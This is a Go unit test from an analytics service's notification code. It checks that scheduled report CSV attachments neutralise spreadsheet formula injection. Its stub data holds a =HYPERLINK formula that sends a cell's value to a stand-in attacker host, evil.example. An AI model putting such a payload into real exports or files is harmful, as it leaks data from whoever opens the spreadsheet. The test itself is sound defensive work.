package notify

import (
	"context"
	"strings"
	"testing"

	"github.com/adnek-com/adnek/internal/i18n"
	"github.com/adnek-com/adnek/internal/semantic"
	"github.com/adnek-com/adnek/internal/sites"
)

type titleRunner struct{}

func (titleRunner) Run(context.Context, semantic.Scope, semantic.Query) (*semantic.Result, error) {
	return &semantic.Result{Rows: [][]any{{`=HYPERLINK("http://evil.example/?"&A1,"click")`, float64(1234567)}},
		Totals: map[string]any{"pageviews": float64(1234567)}}, nil
}

// Review proof: a tracked page title reaches the scheduled report's CSV attachment as a live formula.
func TestReviewReportCSVFormula(t *testing.T) {
	s := &Service{BaseURL: "https://adnek.example", Runner: titleRunner{}, Catalog: semantic.DefaultCatalog()}
	l := labels{cat: s.Catalog, goals: map[int64]string{}, lang: i18n.EN}
	sec := s.section(context.Background(), l, sites.Site{ID: 1, OrgID: 1}, Section{Kind: "top", Metrics: []string{"pageviews"}, Dimension: "title"},
		nil, "UTC", "2026-12-01", "2026-12-07", "2026-11-24", "2026-11-30")
	m, err := s.reportEmail("Acme", Report{ReportFields: ReportFields{Name: "Weekly", CSV: true}},
		reportView{Lang: i18n.EN, Name: "Weekly", Sites: []siteView{{Name: "Shop", Sections: []sectionView{sec}}}})
	if err != nil {
		t.Fatal(err)
	}
	csv := string(m.Attachments[0].Data)
	t.Logf("attachment:\n%s", csv)
	if strings.Contains(csv, "\n\"=HYPERLINK") {
		t.Errorf("VULNERABLE: formula cell not neutralised in report CSV attachment")
	}
	if !strings.Contains(csv, ",1234567\n") {
		t.Errorf("large count not in plain notation")
	}
}
